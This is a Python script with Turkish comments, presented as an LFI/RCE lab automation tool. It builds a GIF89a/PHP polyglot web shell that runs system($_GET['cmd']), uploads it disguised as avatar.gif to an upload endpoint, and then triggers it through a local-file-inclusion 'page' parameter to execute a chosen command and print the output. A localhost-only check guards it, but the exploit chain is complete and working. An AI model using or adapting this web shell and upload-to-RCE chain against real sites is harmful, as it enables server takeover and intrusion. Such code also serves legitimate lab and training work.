#!/usr/bin/env python3

import argparse
import html
import re
import sys
from pathlib import Path
from urllib.parse import urlparse
import io

import requests

def main():
    # 1. Argüman Desteği
    parser = argparse.ArgumentParser(description="LFI/RCE Laboratuvar Otomasyon Betiği")
    parser.add_argument("--target", required=True, help="Hedef URL (örn: http://127.0.0.1/zehirli)")
    parser.add_argument("--cmd", default="whoami", help="Çalıştırılacak sistem komutu")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    parsed = urlparse(target)

    # 2. Güvenlik / Kapsam Kontrolü
    if parsed.scheme != "http" or parsed.hostname not in ("127.0.0.1", "localhost"):
        sys.exit("Hata: Yalnızca yerel laboratuvar (127.0.0.1/localhost) kullanılabilir.")

    if not parsed.path and parsed.path != "/":
        # Kök dizindeysek veya alt dizindeyse path'ı koru, ama temel URL'yi temizle
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    else:
        base_url = target

    print(f"[1] Hedef: {base_url}")
    print(f"[1] Komut: {args.cmd}")

    # 3. Otomatik Payload Üretimi (Bellekten)
    # GIF89a magic byte'ları ve PHP kodu içeren polyglot payload
    php_code = '<?php system($_GET["cmd"]); ?>'
    # GIF başlığı ve dolgu (padding) ekleyerek geçerli bir GIF görünümü ver
    gif_header = b"GIF89a"
    # PHP kodunu bytes'a çevir ve gerekirse null byte ile temizle
    payload_bytes = php_code.encode('utf-8')
    
    # Basit bir poliglot yapısı: Header + PHP Code + Trailing GIF data
    # Birçok LFI bağlamında bu yeterli olur
    full_payload = gif_header + payload_bytes + b"\x00" * 16 # 16 null byte padding

    # 4. Otomatik Yükleme (POST)
    print("[2] Polyglot payload oluşturuldu ve yükleniyor...")
    
    session = requests.Session()
    session.trust_env = False # Proxy env değişkenlerini yok say
    
    # Dosya içeriğini io.BytesIO olarak sarmala
    payload_file = io.BytesIO(full_payload)
    payload_file.name = "avatar.gif"

    try:
        response = session.post(
            base_url + "/upload.php",
            files={
                "avatar": (
                    "avatar.gif",
                    payload_file,
                    "image/gif"
                )
            },
            timeout=15
        )
    except requests.RequestException as e:
        sys.exit(f"Bağlantı hatası (Upload): {e}")

    print(f"[+] Upload HTTP: {response.status_code}")

    if not response.ok:
        sys.exit("Dosya yükleme başarısız oldu.")

    # Yanıttan dosya yolunu regex ile çek
    # Örnek yanıt: "Başarıyla yüklendi: uploads/avatar_abc123.gif"
    match = re.search(r"Başarıyla yüklendi:\s*(uploads/[^\s<\"']+)", response.text)
    
    if not match:
        sys.exit("Dosya yolu alınamadı. Ham yanıt:\n" + response.text[:500])

    uploaded_path = match.group(1)
    print(f"[+] Yüklenen Dosya Yolu: {uploaded_path}")

    # 5. Otomatik Tetikleme ve Çıktı Ayrıştırma (GET)
    # LFI/RCE tetikleme
    print("[3] LFI/RCE tetikleniyor...")
    
    # page parametresine göreli yol verildiğinde sunucunun bunu nasıl çözdüğüne göre
    # genellikle uploads/... yeterli olur. Eğer sunucu kökten referans veriyorsa
    # bu yoldan devam edilir.
    trigger_url = f"{base_url}/index.php"
    params = {
        "page": uploaded_path,
        "cmd": args.cmd
    }

    try:
        result = session.get(trigger_url, params=params, timeout=15)
    except requests.RequestException as e:
        sys.exit(f"Bağlantı hatası (Trigger): {e}")

    print(f"[+] LFI HTTP: {result.status_code}")

    # <pre> bloğunu bul ve temizle
    matches = re.findall(r"<pre[^>]*>(.*?)</pre>", result.text, re.IGNORECASE | re.DOTALL)
    
    if matches:
        # Son <pre> bloğu genellikle en alakalı çıktıdır
        output = html.unescape(matches[-1]).strip()
        
        if output:
            print("\n[+] KOMUT ÇIKTISI:")
            print("-" * 40)
            print(output)
            print("-" * 40)
            print("\n[+] Laboratuvar kontrolü tamamlandı.")
            return

    # Hata durumu
    print("[-] Komut çıktısı <pre> bloğunda bulunamadı.")
    print("[-] Ham yanıt (ilk 500 karakter):")
    print(result.text[:500])

if __name__ == "__main__":
    main()
